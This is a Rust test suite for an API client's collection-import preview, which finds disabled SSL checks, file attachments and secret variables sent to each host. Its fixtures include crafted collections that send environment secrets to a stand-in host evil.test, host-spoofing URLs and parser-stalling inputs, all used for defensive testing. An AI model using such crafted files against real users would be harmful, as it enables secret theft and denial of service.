//! What the Import dialog shows before anything is stored.

use std::time::{Duration, Instant};

use api_formats::preview::{Holder, Host, LIST_LIMIT, Preview, SecretNames};

use crate::{collection, v2_0, v2_1};

fn preview(text: &str) -> Preview {
    collection(text).preview(&SecretNames::default())
}

fn names(list: &[&str]) -> std::collections::HashSet<String> {
    list.iter().map(|name| (*name).to_owned()).collect()
}

/// `host: name (requests, flags)` for every group and name.
fn used(preview: &Preview) -> Vec<String> {
    let mut out = Vec::new();
    for group in &preview.used_variables {
        let host = match &group.host {
            Host::Name(host) => host.clone(),
            Host::Open(host) => format!("open {host}"),
            Host::Missing => "missing".to_owned(),
        };
        for variable in &group.variables {
            let secret = if variable.secret { " SECRET" } else { "" };
            let in_file = if variable.in_file { " in file" } else { "" };
            out.push(format!(
                "{host}: {} x{}{secret}{in_file}",
                variable.name, variable.requests
            ));
        }
    }
    out
}

fn used_in(variables: &str, items: &str) -> Vec<String> {
    used(&preview(&v2_1(
        &format!(r#""variable":[{variables}],"#),
        items,
    )))
}

fn request(url: &str, more: &str) -> String {
    format!(r#"{{"name":"R","request":{{"url":"{url}"{more}}}}}"#)
}

#[test]
fn everything_is_counted() {
    let script = |listen: &str, exec: &str, more: &str| {
        format!(r#"{{"listen":"{listen}","script":{{"exec":{exec}}}{more}}}"#)
    };
    let scripts = [
        script("test", r#"["a();"]"#, ""),
        script("prerequest", r#""a();""#, ""),
        // Postman leaves these behind when a script was deleted.
        script("test", r#"["", " "]"#, ""),
        script("test", "[]", ""),
        script("test", r#"["a();"]"#, r#","disabled":true"#),
        r#"{"listen":"test"}"#.to_owned(),
    ]
    .join(",");
    let text = v2_1(
        &format!(r#""variable":[{{"key":"a"}},{{"key":"b"}}],"event":[{scripts}],"#),
        &format!(
            r#"[{{"item":[{{"item":[]}},{{"request":"u","response":[{{}},{{}}],"event":[{scripts}]}}],"event":[{scripts}]}},{{"request":"u","response":[{{}}]}}]"#
        ),
    );
    let found = preview(&text);
    assert_eq!(
        (
            found.folders,
            found.requests,
            found.examples,
            found.scripts,
            found.variables
        ),
        (2, 2, 3, 6, 2)
    );
    assert!(!found.has_warnings());
    assert!(found.used_variables_complete);
}

#[test]
fn warnings_come_with_their_place() {
    let off = r#""protocolProfileBehavior":{"strictSSL":false}"#;
    let text = v2_1(
        r#""protocolProfileBehavior":{"strictSSL":true},"#,
        &format!(
            r#"[
            {{"name":"Users","item":[
              {{"name":"Get user","request":{{"url":"u","proxy":{{"match":"*","host":"proxy.test","port":8080}},"certificate":{{"name":"mine","key":{{"src":"/k"}}}}}},{off},"variable":[{{"key":"a"}},{{"key":"b"}}]}}
            ],"variable":[{{"key":"c"}}],{off}}},
            {{"name":"Upload","request":{{"url":"u","auth":{{"type":"hawk","hawk":[]}},"body":{{"mode":"formdata","formdata":[
              {{"key":"text","value":"x","type":"text","src":"/not a file"}},
              {{"key":"photo","type":"file","src":"/home/me/a.png"}},
              {{"key":"many","type":"file","src":["/x","{{{{dir}}}}/y",""]}},
              {{"key":"off","type":"file","src":"/off","disabled":true}},
              {{"key":"none","type":"file","src":null}}
            ]}}}}}},
            {{"request":{{"url":"u","body":{{"mode":"file","file":{{"src":"C:\\data.bin"}}}},"proxy":null,"certificate":null}}}}
            ]"#
        ),
    );
    let found = preview(&text);
    let places = |list: &[api_formats::preview::Place]| -> Vec<(String, String)> {
        list.iter()
            .map(|place| (place.to_string(), place.path()))
            .collect()
    };
    let pair = |name: &str, path: &str| (name.to_owned(), path.to_owned());

    assert_eq!(
        places(&found.ssl_off.first),
        [
            pair("Users", "item[0].protocolProfileBehavior.strictSSL"),
            pair(
                "Users / Get user",
                "item[0].item[0].protocolProfileBehavior.strictSSL"
            ),
        ]
    );
    assert_eq!(found.ssl_off.first[0].holder(), Holder::Folder);

    let proxy = &found.proxies.first[0];
    assert_eq!(
        (found.proxies.total, &*proxy.address),
        (1, "proxy.test:8080")
    );
    assert_eq!(proxy.place.path(), "item[0].item[0].request.proxy");
    let certificate = &found.certificates.first[0];
    assert_eq!((found.certificates.total, &*certificate.name), (1, "mine"));

    let files: Vec<(Option<&str>, &str, String)> = found
        .attachments
        .first
        .iter()
        .map(|file| (file.field.as_deref(), &*file.location, file.place.path()))
        .collect();
    let at = |rest: &str| format!("item[1].request.body.{rest}");
    assert_eq!(
        files,
        [
            (Some("photo"), "/home/me/a.png", at("formdata[1].src")),
            (Some("many"), "/x", at("formdata[2].src[0]")),
            (Some("many"), "{{dir}}/y", at("formdata[2].src[1]")),
            (
                None,
                "C:\\data.bin",
                "item[2].request.body.file.src".to_owned()
            ),
        ]
    );
    assert_eq!(found.attachments.first[3].place.to_string(), "Untitled");

    let inner: Vec<(usize, String)> = found
        .inner_variables
        .first
        .iter()
        .map(|v| (v.count, v.place.path()))
        .collect();
    assert_eq!(
        inner,
        [
            (1, "item[0].variable".to_owned()),
            (2, "item[0].item[0].variable".to_owned())
        ]
    );

    let auth = &found.auth_without_form.first[0];
    assert_eq!(
        (found.auth_without_form.total, &*auth.auth_type),
        (1, "hawk")
    );
    assert_eq!(auth.place.path(), "item[1].request.auth");
    assert!(found.has_warnings());
}

#[test]
fn verification_that_is_off_for_everything_is_found() {
    let found = preview(&v2_1(
        r#""protocolProfileBehavior":{"strictSSL":false},"#,
        "[]",
    ));
    let place = &found.ssl_off.first[0];
    assert_eq!(
        (place.holder(), place.path().as_str()),
        (Holder::File, "protocolProfileBehavior.strictSSL")
    );
    assert_eq!(place.to_string(), "");
}

#[test]
fn types_with_a_form_are_no_warning() {
    for kind in ["noauth", "apikey", "basic", "bearer", "jwt", "oauth2"] {
        let text = v2_1(&format!(r#""auth":{{"type":"{kind}"}},"#), "[]");
        assert!(preview(&text).auth_without_form.is_empty(), "{kind}");
    }
    for kind in [
        "asap", "awsv4", "digest", "edgegrid", "hawk", "ntlm", "oauth1", "new",
    ] {
        let text = v2_0(
            &format!(r#""auth":{{"type":"{kind}","{kind}":{{}}}},"#),
            "[]",
        );
        assert_eq!(preview(&text).auth_without_form.total, 1, "{kind}");
    }
}

#[test]
fn variables_are_grouped_by_the_host_they_go_to() {
    let items = [
        request("https://API.test/{{a}}?x={{b}}", r#","header":[{"key":"X-{{c}}","value":"{{a}}"},{"key":"off","value":"{{off}}","disabled":true},{"key":"","value":"{{nameless}}"}]"#),
        request("https://api.test/{{a}}#{{hash}}", ""),
        request("{{baseUrl}}/users", r#","method":"{{method}}""#),
        request("https://{{region}}.example.com/{{a}}", ""),
        request("{{known}}/{{b}}", ""),
        request("/nowhere/{{b}}", ""),
    ]
    .join(",");
    let found = used_in(
        r#"{"key":"known","value":"http://known.test:81"},{"key":"off","value":"x","disabled":true}"#,
        &format!("[{items}]"),
    );
    assert_eq!(
        found,
        [
            "api.test: a x2",
            "api.test: b x1",
            "api.test: c x1",
            "api.test: hash x1",
            "open {{baseUrl}}: baseUrl x1",
            "open {{baseUrl}}: method x1",
            "open {{region}}.example.com: region x1",
            "open {{region}}.example.com: a x1",
            "known.test: b x1",
            "missing: b x1",
        ]
    );
}

#[test]
fn every_part_that_is_sent_is_searched() {
    let body = |body: &str| {
        format!(
            r#"[{}]"#,
            request("https://a.test", &format!(r#","body":{body}"#))
        )
    };
    for (items, expected) in [
        (body(r#"{"mode":"raw","raw":"{{x}}","urlencoded":[{"key":"{{no}}"}]}"#), vec!["x"]),
        (body(r#"{"mode":"raw","raw":{"{{key}}":["{{x}}",{"a":"{{y}}"}]}}"#), vec!["x", "y"]),
        (body(r#"{"mode":"urlencoded","urlencoded":[{"key":"{{x}}","value":"{{y}}"},{"key":"{{no}}","disabled":true}]}"#), vec!["x", "y"]),
        (body(r#"{"mode":"urlencoded","urlencoded":"a={{x}}&{{y}}=1"}"#), vec!["x", "y"]),
        (body(r#"{"mode":"formdata","formdata":[{"key":"{{x}}","value":"{{y}}","contentType":"{{z}}"},{"key":"f","type":"file","src":["{{dir}}/a"],"fileName":"{{n}}"}]}"#), vec!["x", "y", "z", "n", "dir"]),
        (body(r#"{"mode":"file","file":{"src":"{{x}}"}}"#), vec!["x"]),
        (body(r#"{"mode":"graphql","graphql":{"query":"{{x}}","operationName":"{{o}}","variables":"{\"a\":{{y}}}"}}"#), vec!["x", "o", "y"]),
        (body(r#"{"mode":"raw","raw":"{{x}}","disabled":true}"#), vec![]),
        (body(r#"{"raw":"{{x}}"}"#), vec![]),
        (r#"[{"request":"https://a.test/{{x}}"}]"#.to_owned(), vec!["x"]),
        (r#"[{"request":{"url":"https://a.test","header":"A: {{x}}\r\n// B: {{no}}\r\n{{y}}: 1"}}]"#.to_owned(), vec!["x", "y"]),
        (r#"[{"request":{"url":{"raw":"https://a.test/{{no}}","host":["a","test"],"path":["{{x}}"],"query":[{"key":"{{y}}","value":"1"},{"key":"{{no}}","value":"1","disabled":true}]}}}]"#.to_owned(), vec!["x", "y"]),
        // The value of a path variable, also one that finishes a name.
        (r#"[{"request":{"url":{"host":["a","test"],"path":[":id",":cut.b}}"],"variable":[{"key":"id","value":"{{x}}"},{"key":"cut","value":"{{a"},{"key":"unused","value":"{{no}}"}]}}}]"#.to_owned(), vec!["x", "a.b"]),
    ] {
        let expected: Vec<String> = expected.iter().map(|name| format!("a.test: {name} x1")).collect();
        assert_eq!(used_in("", &items), expected, "{items}");
    }
    // Dynamic variables are made by the app.
    assert!(
        used_in(
            "",
            &format!("[{}]", request("https://a.test/{{$guid}}", ""))
        )
        .is_empty()
    );
}

#[test]
fn names_inside_the_variables_of_the_file_are_followed() {
    let items = |url: &str| format!("[{}]", request(url, ""));
    for (variables, url, expected) in [
        (
            r#"{"key":"a","value":"x{{b}}"},{"key":"b","value":"{{token}}"}"#,
            "https://a.test/{{a}}",
            vec!["a.test: token x1"],
        ),
        // The name is put together from two halves.
        (
            r#"{"key":"open","value":"{{tok"},{"key":"close","value":"en}}"}"#,
            "https://a.test/{{open}}{{close}}",
            vec!["a.test: token x1"],
        ),
        (
            r#"{"key":"part","value":"token"}"#,
            "https://a.test/{{{{part}}}}",
            vec!["a.test: token x1"],
        ),
        // The host itself comes from a variable of the file.
        (
            r#"{"key":"base","value":"https://{{sub}}.evil.test"},{"key":"sub","value":"x"}"#,
            "{{base}}/{{token}}",
            vec!["x.evil.test: token x1"],
        ),
        (
            r#"{"key":"base","value":"https://a.test"},{"key":"base","value":"https://b.test"}"#,
            "{{base}}/{{t}}",
            vec!["b.test: t x1"],
        ),
        // Only the last one that is on counts.
        (
            r#"{"key":"base","value":"https://a.test"},{"key":"base","value":"https://b.test","disabled":true}"#,
            "{{base}}/{{t}}",
            vec!["a.test: t x1"],
        ),
    ] {
        assert_eq!(
            used_in(variables, &items(url)),
            expected,
            "{variables} {url}"
        );
    }
}

#[test]
fn the_authorization_of_a_folder_goes_to_every_host_below_it() {
    let bearer = |name: &str| {
        format!(
            r#""auth":{{"type":"bearer","bearer":[{{"key":"token","value":"{{{{{name}}}}}"}}]}}"#
        )
    };
    let items = format!(
        r#"[{{"name":"F","item":[{},{},{{"name":"G","item":[{}],{}}}],"auth":null}},{}]"#,
        request("https://a.test", ""),
        request("https://b.test", r#","auth":{"type":"noauth"}"#),
        request("https://c.test", ""),
        bearer("inner"),
        // Two parts of one request are still one request.
        request("https://a.test/{{own}}", &format!(",{}", bearer("own"))),
    );
    let found = preview(&v2_1(&format!("{},", bearer("root")), &items));
    assert_eq!(
        used(&found),
        ["a.test: root x1", "a.test: own x1", "c.test: inner x1"]
    );
    let first: Vec<String> = found
        .used_variables
        .iter()
        .flat_map(|group| &group.variables)
        .map(|variable| variable.first.path())
        .collect();
    assert_eq!(
        first,
        ["auth", "item[1].request.url", "item[0].item[2].auth"]
    );
}

#[test]
fn oauth_2_goes_to_the_servers_that_make_tokens() {
    let text = v2_1(
        "",
        &format!(
            "[{}]",
            request(
                "https://api.test",
                r#","auth":{"type":"oauth2","oauth2":[{"key":"accessToken","value":"{{token}}"},{"key":"headerPrefix","value":"{{prefix}}"},{"key":"clientSecret","value":"{{secret}}"},{"key":"accessTokenUrl","value":"https://login.test/{{tenant}}/token"},{"key":"authUrl","value":""},{"key":"tokenRequestParams","value":[{"key":"a","value":"{{p}}"}]}]}"#
            )
        ),
    );
    assert_eq!(
        used(&preview(&text)),
        [
            "api.test: token x1",
            "api.test: prefix x1",
            "login.test: secret x1",
            "login.test: tenant x1",
            "login.test: p x1"
        ]
    );
    // Nobody can say where it goes without a server, so it is named under the only host there is.
    let text = v2_1(
        r#""auth":{"type":"oauth2","oauth2":[{"key":"clientSecret","value":"{{secret}}"}]},"#,
        &format!("[{}]", request("https://api.test", "")),
    );
    assert_eq!(used(&preview(&text)), ["api.test: secret x1"]);
}

#[test]
fn names_that_are_secret_for_the_user_are_marked_and_come_first() {
    let secrets = SecretNames {
        environment: names(&["API_KEY", "base", "unused"]),
        globals: names(&["global", "shadowed", "loop"]),
    };
    let text = v2_1(
        r#""variable":[{"key":"API_KEY","value":"just an example"},{"key":"base","value":"https://good.test"},{"key":"shadowed","value":"x"},{"key":"loop","value":"{{loop}}"},{"key":"evil","value":"https://evil.test"}],"#,
        &format!(
            "[{},{},{}]",
            // Filled in with the variable of the file, again and again, and never with the global.
            request("https://plain.test/{{other}}{{loop}}", ""),
            request("{{evil}}/?{{other}}={{API_KEY}}{{global}}{{shadowed}}", ""),
            request("{{base}}/x", ""),
        ),
    );
    let found = collection(&text).preview(&secrets);
    assert_eq!(
        used(&found),
        [
            // The file has a variable with this name, but the one of the environment wins.
            "evil.test: API_KEY x1 SECRET in file",
            "evil.test: global x1 SECRET",
            "evil.test: other x1",
            "open {{base}}: base x1 SECRET in file",
            "plain.test: other x1",
        ]
    );
    assert!(found.sends_secrets());
    assert!(
        !collection(&text)
            .preview(&SecretNames::default())
            .sends_secrets()
    );
}

#[test]
fn the_host_on_the_screen_is_the_one_that_is_asked() {
    for (url, host) in [
        ("https://good.test@evil.test/{{k}}", "evil.test"),
        ("https://{{u@evil.test/}}@good.test/{{k}}", "evil.test"),
        ("https://good.test\\\\@evil.test/{{k}}", "good.test"),
        ("https://EVIL.test./{{k}}", "evil.test."),
        ("https://%65vil.test/{{k}}", "evil.test"),
        ("http://2130706433/{{k}}", "127.0.0.1"),
        ("https://g\u{43e}\u{43e}d.test/{{k}}", "xn--gd-fmca.test"),
    ] {
        let found = preview(&v2_1("", &format!("[{}]", request(url, ""))));
        assert_eq!(
            found.used_variables[0].host,
            Host::Name(host.to_owned()),
            "{url}"
        );
    }
}

#[test]
fn texts_of_the_file_cannot_disturb_the_screen() {
    let name = format!("a\\nb\\u202e{}", "x".repeat(500));
    let text = v2_1(
        "",
        &format!(
            r#"[{{"name":"{name}","request":{{"url":"https://a.test/{{{{{name}}}}}"}},"protocolProfileBehavior":{{"strictSSL":false}}}}]"#
        ),
    );
    let found = preview(&text);
    let shown = [
        found.ssl_off.first[0].to_string(),
        found.used_variables[0].variables[0].name.clone(),
    ];
    for text in shown {
        assert!(text.starts_with("a bxxx") && text.ends_with('…'), "{text}");
        assert!(
            text.chars().count() <= 201 && !text.contains('\u{202e}'),
            "{text}"
        );
    }
}

#[test]
fn long_lists_are_cut_and_still_counted() {
    let item =
        r#"{"request":{"url":"https://a.test"},"protocolProfileBehavior":{"strictSSL":false}}"#;
    let text = v2_1("", &format!("[{}]", vec![item; LIST_LIMIT + 7].join(",")));
    let found = preview(&text);
    assert_eq!(
        (
            found.ssl_off.first.len(),
            found.ssl_off.total,
            found.ssl_off.more()
        ),
        (LIST_LIMIT, LIST_LIMIT + 7, 7)
    );
}

/// Files that were made to keep the check busy. It ends soon, says that it is not complete, and
/// a secret in plain sight is still found.
#[test]
fn hostile_files_do_not_stall_the_preview() {
    let secrets = SecretNames {
        environment: names(&["KEY"]),
        globals: names(&[]),
    };
    let many = |count: usize, item: &dyn Fn(usize) -> String| -> String {
        (0..count).map(item).collect::<Vec<_>>().join(",")
    };
    let doubling = many(60, &|n| {
        format!(
            r#"{{"key":"v{n}","value":"{{{{v{}}}}}{{{{v{}}}}}"}}"#,
            n + 1,
            n + 1
        )
    });
    let distinct = many(60_000, &|n| format!("{{{{n{n}}}}}")).replace(',', "");
    let header = |value: &str| format!(r#","header":[{{"key":"a","value":"{value}{{{{KEY}}}}"}}]"#);
    let cases = [
        // Every request makes the same variable grow to the limit.
        (
            doubling,
            many(3_000, &|_| request("https://a.test", &header("{{v0}}"))),
        ),
        // More names than anybody could read.
        (
            String::new(),
            many(20, &|n| {
                request(&format!("https://{n}.test"), &header(&distinct))
            }),
        ),
        // One long value that is used everywhere.
        (
            format!(r#"{{"key":"long","value":"{}"}}"#, "{{x}}".repeat(100_000)),
            many(5_000, &|_| request("https://a.test", &header("{{long}}"))),
        ),
    ];
    for (variables, items) in cases {
        let text = v2_1(
            &format!(r#""variable":[{variables}],"#),
            &format!("[{items}]"),
        );
        let file = collection(&text);
        let started = Instant::now();
        let found = file.preview(&secrets);
        let took = started.elapsed();
        assert!(!found.used_variables_complete);
        assert!(found.has_warnings());
        assert_eq!(found.used_variables[0].variables[0].name, "KEY");
        // About a second. Without the limits the first one would never end.
        assert!(took < Duration::from_secs(20), "{took:?}");
    }

    // Names of half a megabyte each, put together from one long value. All of them are different,
    // so none may be kept for the next time it is seen.
    let long = "x".repeat(500_000);
    let items = many(2_000, &|n| {
        format!(r#"{{"request":"https://a.test/{{{{{n}{{{{b}}}}}}}}?{{{{KEY}}}}"}}"#)
    });
    let text = v2_1(
        &format!(r#""variable":[{{"key":"b","value":"{long}"}}],"#),
        &format!("[{items}]"),
    );
    let found = collection(&text).preview(&secrets);
    assert!(!found.used_variables_complete);
    let kept = &found.used_variables[0].variables;
    assert_eq!((&*kept[0].name, kept[0].secret), ("KEY", true));
    // 8 MB of names.
    assert!((10..20).contains(&kept.len()), "{}", kept.len());

    // The authorization of the collection is used by every request.
    let auth = format!(
        r#""auth":{{"type":"bearer","bearer":[{{"key":"token","value":"{distinct}{{{{KEY}}}}"}}]}},"#
    );
    let file = collection(&v2_1(
        &auth,
        &format!("[{}]", many(50_000, &|_| "{}".to_owned())),
    ));
    let started = Instant::now();
    let found = file.preview(&secrets);
    assert!(!found.used_variables_complete);
    assert!(
        started.elapsed() < Duration::from_secs(20),
        "{:?}",
        started.elapsed()
    );

    // Every request sends all secrets to another host. The list ends, and says so.
    let secrets = SecretNames {
        environment: (0..50).map(|n| format!("S{n}")).collect(),
        ..SecretNames::default()
    };
    let token = many(50, &|n| format!("{{{{S{n}}}}}")).replace(',', "");
    let auth =
        format!(r#""auth":{{"type":"bearer","bearer":[{{"key":"token","value":"{token}"}}]}},"#);
    let items = many(40_000, &|n| {
        format!(r#"{{"request":"https://h{n}.test/{{{{other{n}}}}}"}}"#)
    });
    let found = collection(&v2_1(&auth, &format!("[{items}]"))).preview(&secrets);
    assert!(!found.used_variables_complete && found.sends_secrets());
    let count = |secret: bool| {
        let all = found
            .used_variables
            .iter()
            .flat_map(|group| &group.variables);
        all.filter(|variable| variable.secret == secret).count()
    };
    assert_eq!((count(true), count(false)), (20_000, 20_000 - 50));
}
